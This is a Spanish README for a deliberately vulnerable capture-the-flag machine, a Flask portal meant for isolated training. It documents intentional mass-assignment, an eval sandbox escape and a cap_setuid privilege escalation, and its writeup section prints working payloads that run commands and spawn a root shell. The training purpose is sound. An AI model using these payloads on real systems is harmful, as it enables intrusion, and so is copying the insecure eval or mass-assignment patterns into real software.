# ScriptNest — Máquina vulnerable 3

> ⚠️ **Entorno deliberadamente vulnerable.** Esta imagen contiene fallos de
> seguridad **intencionales** (Broken Access Control, RCE por sandbox escape en
> Python, escalada a root por capability) con fines educativos. Está pensada
> **exclusivamente** para ejecutarse dentro del laboratorio aislado del motor de
> DominioHackCTF: contenedor efímero bajo **gVisor (`runsc`)**, en una red bridge
> **sin salida a internet ni acceso al host**. **No** desplegar en una red real
> ni ejecutar fuera del laboratorio.

Dificultad: **Medium–Hard**. Especificación completa en `SCRIPTNEST.md`.

## Estado

**Completa y probada (bajo gVisor, cadena verificada de extremo a extremo — 04-dic).**
Portal interno ficticio en Python + Flask. La app corre como usuario **sin
privilegios** (`web`); el privesc es del sistema (un binario con `cap_setuid`).

1. **Broken Access Control (mass-assignment):** `POST /profile` aplica a ciegas
   los campos enviados a la fila del usuario. Enviar `is_admin=1` promueve la
   cuenta a administrador ⇒ acceso al panel `/admin`.
2. **RCE por sandbox escape:** el ejecutor de `/admin` evalúa una expresión
   Python con `eval` y builtins vacíos + lista negra ingenua. Se escapa con la
   jerarquía de clases (`().__class__.__bases__[0].__subclasses__()`) ⇒ ejecución
   de comandos como `web` ⇒ **flag de usuario**.
3. **Escalada a root (capability):** `getcap -r /` revela un binario con
   `cap_setuid+ep`; abusarlo (GTFOBins → *Capabilities*) hace `setuid(0)` ⇒
   **flag de root**.

Tercer stack del catálogo (máquina 1 = PHP/Apache/MariaDB; máquina 2 =
Node/Express/EJS; **máquina 3 = Python/Flask**) y tres conceptos nuevos.

## Ejecutar en un solo paso

```bash
cd docker/Machines/ScriptNest
docker compose up --build        # construye y levanta (bajo gVisor, en 127.0.0.1:8083)
# ... probar en http://localhost:8083
docker compose down              # detener y eliminar
```

## Estructura

```
ScriptNest/
├── Dockerfile              Python 3.12 + Flask; usuario web + binario sn-maint (cap_setuid)
├── docker-compose.yml      Ejecución local (127.0.0.1:8083, runsc)
├── scripts/entrypoint.sh   setcap cap_setuid+ep a sn-maint + arranca Flask como web
├── flags/
│   ├── user.txt            Legible por web tras el RCE (/home/web/user.txt)
│   └── root.txt            Tras el privesc por capability (solo root: /root/root.txt)
└── src/
    ├── app.py              App Flask (auth + mass-assignment en /profile + ejecutor /admin)
    ├── requirements.txt    Flask
    └── templates/          login, register, dashboard, profile, admin, forbidden
```

## Cadena de explotación (writeup resumido)

1. **Acceso:** registrar una cuenta en `/register` (rol estándar, `is_admin=0`).
2. **Broken Access Control:** en `POST /profile` (que solo muestra
   `display_name`/`email`) agregar el campo `is_admin=1` por curl/DevTools/Burp
   → la cuenta queda como **administrador** → `/admin` deja de dar 403.
3. **RCE (sandbox escape):** el ejecutor de `/admin` corre `eval(code, {'__builtins__': {}})`
   con lista negra de subcadenas. No se puede `import`/`os` directo, pero:
   ```python
   [x.__init__.__globals__['popen']('id').read() for x in ().__class__.__bases__[0].__subclasses__() if x.__name__=='_wrap_close']
   ```
   ejecuta comandos como `web` y devuelve la salida. `cat /home/web/user.txt` → **flag de usuario**.
4. **Enumeración:** vía el RCE, `getcap -r / 2>/dev/null` → `/usr/local/bin/sn-maint cap_setuid=ep`.
5. **Escalada a root (GTFOBins capabilities):**
   ```bash
   sn-maint -c 'import os; os.setuid(0); os.system("/bin/bash")'      # shell root
   sn-maint -c 'import os; os.setuid(0); print(open("/root/root.txt").read())'
   ```
   → **flag de root**.

## Flags

| Flag | Dónde | Cómo se obtiene |
|---|---|---|
| `user.txt` | `/home/web/user.txt` | RCE (sandbox escape) en el ejecutor de `/admin` |
| `root.txt` | `/root/root.txt` | Privesc por capability (`cap_setuid` en `sn-maint`) |

Las flags viven en texto plano **solo** dentro de la imagen. En la base de datos
de la plataforma se guarda únicamente su hash (SHA-256 + salt).

## Registro en el sistema

| Campo | Valor |
|---|---|
| Nombre | ScriptNest |
| Slug | `scriptnest` |
| Imagen Docker | `scriptnest:latest` |
| Puerto interno | `5000` |
| Categoría | `rce` (acceso roto + RCE + privesc) |
| Dificultad | `medium` (o `hard`) |

Ver `docs/CREAR_MAQUINAS.md` para el alta por el panel admin (crear máquina,
cargar las dos flags, activar). La imagen debe construirse en el backend
(`docker build -t scriptnest:latest .`) antes de iniciar el lab.

## Notas de diseño

- **Un solo contenedor** Python + Flask (modelo "llegar y levantar").
- **Sin persistencia**: SQLite efímero, estado limpio en cada arranque.
- La app corre como **web** (sin privilegios): el RCE por sí solo no alcanza
  `/root/root.txt`, obligando a la escalada por capability.
- **gVisor**: la escalada evita `sudo`/setuid (no honrados bajo `runsc`, H-12) y
  usa una **file-capability** (`cap_setuid+ep`), que gVisor **sí** honra (H-26).
  Esto conserva el valor pedagógico de consultar **GTFOBins**.
- El `setcap` se aplica en el **entrypoint** (runtime, como root) para garantizar
  que el xattr `security.capability` quede presente bajo gVisor.
- A diferencia de FileLeak, el RCE se puede operar **sin reverse shell** (el
  ejecutor devuelve la salida), aunque también admite shell por VPN.
